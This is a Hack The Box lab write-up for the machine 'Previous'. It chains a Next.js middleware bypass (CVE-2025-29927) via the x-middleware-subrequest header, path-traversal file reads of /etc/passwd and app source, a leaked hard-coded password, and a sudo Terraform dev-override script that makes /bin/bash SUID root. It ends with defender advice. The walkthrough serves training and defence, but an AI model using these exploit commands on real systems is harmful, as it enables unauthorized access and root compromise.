---
aliases: ["/writeups/htb-previous/"]
title: "HTB — Previous"
date: 2026-11-20
side: "red"
summary: "A Next.js middleware-auth bypass (CVE-2025-29927) opens an unguarded download route, LFI through it leaks the compiled NextAuth source with a hard-coded credential, and a sudo Terraform apply with a dev-override provider runs attacker code as root."
tags: ["htb-machine", "nextjs", "cve-2025-29927", "lfi", "terraform", "linux-privesc"]
---
**Box:** Previous &nbsp;·&nbsp; **OS:** Linux &nbsp;·&nbsp; **Difficulty:** Medium &nbsp;·&nbsp; **IP:** 10.10.11.83

{{< figure src="solved.png" alt="HTB solved badge for Previous" class="solved-badge" >}}

Previous is a modern web chain: a Next.js app whose middleware-based auth can be skipped with a single header (CVE-2025-29927), an LFI hiding behind that bypass, and a root escalation that abuses Terraform's provider *dev-override* mechanism under `sudo`. The theme throughout is "trusting the framework to enforce the boundary."

## Recon

```bash
sudo nmap -sV -sC 10.10.11.83
```

SSH (22) and nginx (80) redirecting to `previous.htb`. A `dirsearch` pass finds a `/signin` page but nothing that bypasses login directly:

{{< figure src="01-signin.png" alt="The Previous /signin login page" caption="The /signin page — no direct bypass, so enumeration moves to the /api routes." >}}

## Foothold — middleware bypass + LFI

Next.js versions affected by **CVE-2025-29927** honor the internal `x-middleware-subrequest` header, which tells the framework a request already passed through middleware — so sending it skips the auth middleware entirely. Scanning `/api` with that header exposes routes that should be gated, including a suspicious `/api/download`:

```bash
dirsearch -u http://previous.htb/api \
  -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
```

Fuzzing its parameter name reveals `example`, and the handler is a classic path-traversal LFI:

```bash
curl 'http://previous.htb/api/download?example=../../../../etc/passwd' \
  -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
# root:x:0:0:... node:x:1000... nextjs:x:1001...
```

Reading the environment confirms a Next.js app rooted at `/app`, so pull the compiled NextAuth handler out of the build:

```bash
curl 'http://previous.htb/api/download?example=../../../../app/.next/server/pages/api/auth/%5B...nextauth%5D.js' \
  -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware'
```

The authorize function has a hard-coded fallback credential:

```javascript
credentials?.username === "jeremy" &&
credentials.password === (process.env.ADMIN_SECRET ?? "MyNameIsJeremyAndILovePancakes")
```

Those credentials reuse to SSH:

```bash
ssh jeremy@previous.htb      # MyNameIsJeremyAndILovePancakes
```

## Privilege escalation — sudo Terraform dev-override

`jeremy` can run a specific Terraform apply as root:

```bash
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

The `main.tf` calls a custom provider, `previous.htb/terraform/examples`. Terraform supports **provider dev-overrides** via a CLI config file (`TF_CLI_CONFIG_FILE`) that points a provider's source address at a local binary — and that binary runs under the same privileges as Terraform. Because the override path is read from an environment variable the user controls, `jeremy` can point the provider at an executable of his own; when root runs the apply, the "provider" executes as root.

Set up a malicious provider binary and a dev-override config, then trigger the privileged apply:

```bash
# provider "binary" that SUIDs bash
cat > ~/privesc/terraform-provider-examples_v0.1_linux_amd64 <<'EOF'
#!/bin/bash
chmod u+s /bin/bash
EOF
chmod +x ~/privesc/terraform-provider-examples_v0.1_linux_amd64

cat > ~/privesc/dev.tfrc <<'EOF'
provider_installation {
  dev_overrides { "previous.htb/terraform/examples" = "/home/jeremy/privesc" }
  direct {}
}
EOF
export TF_CLI_CONFIG_FILE=~/privesc/dev.tfrc
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform fails to load the "plugin" schema — but it executed the file first, which is all that was needed. `/bin/bash` is now SUID root:

```bash
ls -la /bin/bash
# -rwsr-xr-x 1 root root ... /bin/bash
bash -p
bash-5.1# cat /root/root.txt
# c7553***************************
```

## What a defender should have caught

- **An out-of-date Next.js (CVE-2025-29927).** Middleware-enforced auth that a header can skip is no auth at all. Patch Next.js, and never rely on middleware alone for authorization on sensitive API routes — enforce it in the handler too.
- **A hard-coded fallback credential.** `?? "MyNameIsJeremyAndILovePancakes"` ships a working password in the bundle. Secrets belong in the environment with no baked-in default, and the compiled app shouldn't be readable via a traversal bug in the first place.
- **A path-traversal download handler.** `/api/download?example=` concatenates user input into a file path. Canonicalize and confine to an allow-listed directory; reject `..`.
- **`sudo terraform apply` that honors user environment.** Allowing a user to run Terraform as root while `TF_CLI_CONFIG_FILE` and provider overrides remain under their control is arbitrary root code execution. Scrub the environment in the sudoers rule (`env_reset`), pin the provider, and avoid granting `sudo` on tools that load user-supplied plugins.
